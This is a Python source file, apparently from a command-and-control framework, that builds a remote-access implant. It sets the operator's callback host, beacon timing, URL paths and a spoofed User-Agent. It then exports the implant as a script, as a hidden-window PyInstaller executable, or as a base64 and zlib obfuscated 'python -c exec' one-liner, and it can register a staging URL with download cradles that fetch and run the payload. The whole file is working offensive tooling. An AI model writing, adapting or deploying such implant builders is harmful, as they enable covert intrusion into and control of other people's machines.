import asyncio
import base64
import pathlib
import shutil
import tempfile
import zlib

import python_minifier

from consortium.api.models.enums import StageSourceType
from consortium.framework.agents import (
    BaseAgentGenerator,
    BaseAgentGeneratorBuildStep,
)
from consortium.framework.service_exceptions import StagingServiceError
from consortium.framework.signal_exceptions import (
    AgentGeneratorBuildStepRuntimeError,
    AgentGeneratorStartError,
)

from .agent_source.assembler import ALL_CAPABILITIES, assemble_agent_source
from .staging_cradles import (
    build_stage_url,
    get_cradle_extension,
    render_cradle,
)


class BuildAgent(BaseAgentGeneratorBuildStep):
    name = "Build Agent"
    description = (
        "Build and export the agent as a Python script, oneliner command, or "
        "self-extracting PyInstaller executable."
    )

    async def build(self, parameters: dict) -> None:
        raw_capabilities = parameters.get("capabilities")
        if isinstance(raw_capabilities, dict):
            enabled_capabilities = [
                name for name in ALL_CAPABILITIES if raw_capabilities.get(name, False)
            ]
        else:
            enabled_capabilities = list(ALL_CAPABILITIES)

        template_source_code = assemble_agent_source(
            agent_source_dir=self.root_directory / "agent_source",
            enabled_capabilities=enabled_capabilities,
        )

        replacements = {
            'TRANSPORT = "http"': f"TRANSPORT = {repr(parameters.get('transport', 'http'))}",
            'REMOTE_HOST = "127.0.0.1"': f"REMOTE_HOST = {repr(parameters['remote_host'])}",
            "REMOTE_PORT = 1337": f"REMOTE_PORT = {repr(parameters['remote_port'])}",
            "SLEEP_TIME = 1.0": f"SLEEP_TIME = {repr(parameters['sleep_time'])}",
            "SLEEP_TIME_JITTER = 0.5": f"SLEEP_TIME_JITTER = {repr(parameters['sleep_time_jitter'])}",
            'TASKS_URL_PATHS = ["/tasks"]': f"TASKS_URL_PATHS = {repr(parameters['tasks_url_paths'])}",
            'RESULTS_URL_PATHS = ["/results"]': f"RESULTS_URL_PATHS = {repr(parameters['results_url_paths'])}",
            'REGISTRATION_URL_PATHS = ["/register"]': f"REGISTRATION_URL_PATHS = {repr(parameters['registration_url_paths'])}",
            'WS_URL_PATHS = ["/ws"]': f"WS_URL_PATHS = {repr(parameters.get('ws_url_paths', ['/ws']))}",
            'EXTRA_HEADERS = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:146.0)"}': f"EXTRA_HEADERS = {repr(parameters['extra_headers'])}",
        }
        lines = [
            replacements.get(line, line) for line in template_source_code.splitlines()
        ]
        # Strip debugging code (logging output and imports) if debug is not enabled
        if not parameters["debug"]:
            lines = [line for line in lines if not line.rstrip().endswith("# DEBUG")]
        source_code = "\n".join(lines)

        if parameters["minify"]:
            source_code = python_minifier.minify(source_code)

        if parameters["format"] == "script":
            staged_payload = await self.services.agent_templates_payloads.create_file(
                build_parameters=parameters,
                content=source_code,
                name=f"{parameters['filename']}.py",
            )
            stage_kind = "python_script"
            is_windows_binary = False
        elif parameters["format"] == "executable":
            with tempfile.TemporaryDirectory() as temp_dir:
                temp_path = pathlib.Path(temp_dir)
                agent_source_path = temp_path / "agent.py"
                agent_source_path.write_text(source_code, encoding="utf-8")

                process = await asyncio.create_subprocess_exec(
                    "pyinstaller",
                    "--onefile",
                    "--windowed",
                    "--distpath",
                    str(temp_path / "dist"),
                    "--workpath",
                    str(temp_path / "build"),
                    "--specpath",
                    str(temp_path),
                    "--name",
                    parameters["filename"],
                    str(agent_source_path),
                    stdout=asyncio.subprocess.PIPE,
                    stderr=asyncio.subprocess.PIPE,
                )
                stdout, stderr = await process.communicate()

                if process.returncode != 0:
                    raise AgentGeneratorBuildStepRuntimeError(
                        f"PyInstaller failed to build the agent executable. "
                        f"Standard error output: {stderr.decode(errors='replace')}"
                    )

                dist_path = temp_path / "dist"
                exe_candidates = [p for p in dist_path.iterdir() if p.is_file()]
                if not exe_candidates:
                    raise AgentGeneratorBuildStepRuntimeError(
                        "PyInstaller completed successfully but no output file "
                        f"was found in the dist directory '{dist_path}'."
                    )
                exe_path = exe_candidates[0]

                staged_payload = await self.services.agent_templates_payloads.add_file(
                    build_parameters=parameters,
                    path=exe_path,
                    name=exe_path.name,
                )
                stage_kind = "executable"
                is_windows_binary = exe_path.suffix.lower() == ".exe"
        elif parameters["format"] == "oneliner":
            compressed = base64.b64encode(
                zlib.compress(source_code.encode("utf-8"), level=9)
            ).decode("ascii")
            await self.services.agent_templates_payloads.create_file(
                build_parameters=parameters,
                content='python -c "import base64,zlib;exec(zlib.decompress('
                f'base64.b64decode({compressed!r})))"',
                name=f"{parameters['filename']}.txt",
            )
            return
        else:
            raise AgentGeneratorBuildStepRuntimeError(
                f"Unknown agent format '{parameters['format']}' specified when "
                "building the agent."
            )

        if not parameters["enable_staging"]:
            return

        cradle = parameters["staging_cradle"]
        staging_format = parameters["staging_format"]
        try:
            stage = await self.services.staging.create(
                source_type=StageSourceType.PAYLOAD,
                resource_id=staged_payload.resource_id,
                key=parameters["staging_key"],
                name=f"{parameters['filename']} stage",
                description=(
                    f"Staged Python Eula agent for {cradle} ({staging_format})."
                ),
                max_downloads=parameters["staging_max_downloads"],
            )
        except StagingServiceError as exc:
            raise AgentGeneratorBuildStepRuntimeError(exc.message) from None

        stage_identifier = stage.key if stage.key is not None else str(stage.stage_id)
        stage_url = build_stage_url(
            host=parameters["staging_host"] or parameters["remote_host"],
            port=(
                parameters["staging_port"]
                if parameters["staging_port"] is not None
                else parameters["remote_port"]
            ),
            url_path_prefix=parameters["staging_url_path_prefix"],
            stage_identifier=stage_identifier,
        )
        cradle_content = render_cradle(
            cradle=cradle,
            staging_format=staging_format,
            stage_url=stage_url,
            stage_kind=stage_kind,
            is_windows_binary=is_windows_binary,
        )
        extension = get_cradle_extension(
            cradle=cradle,
            staging_format=staging_format,
        )
        await self.services.agent_templates_payloads.create_file(
            build_parameters=parameters,
            content=cradle_content,
            payload_data={
                "stage_id": str(stage.stage_id),
                "stage_key": stage.key,
                "stage_url": stage_url,
                "staged_payload_id": str(staged_payload.resource_id),
                "staging_cradle": cradle,
                "staging_format": staging_format,
            },
            name=f"{parameters['filename']}_stager{extension}",
        )
        assert self.event_logger is not None
        await self.event_logger.info(
            f"Registered stage '{stage.stage_id}' at {stage_url}"
        )
        if staging_format == "oneliner":
            await self.event_logger.info(f"Stager oneliner: {cradle_content}")


class AgentGenerator(BaseAgentGenerator):
    agent_generator_build_steps = [
        BuildAgent,
    ]

    async def on_started(self) -> None:
        if (
            self.parameters["format"] == "executable"
            and shutil.which("pyinstaller") is None
        ):
            raise AgentGeneratorStartError(
                "For the `format` option set to 'executable', the `pyinstaller` "
                "tool is required to build a frozen executable of the agent, however, "
                "no such package was found on the system's path."
            )
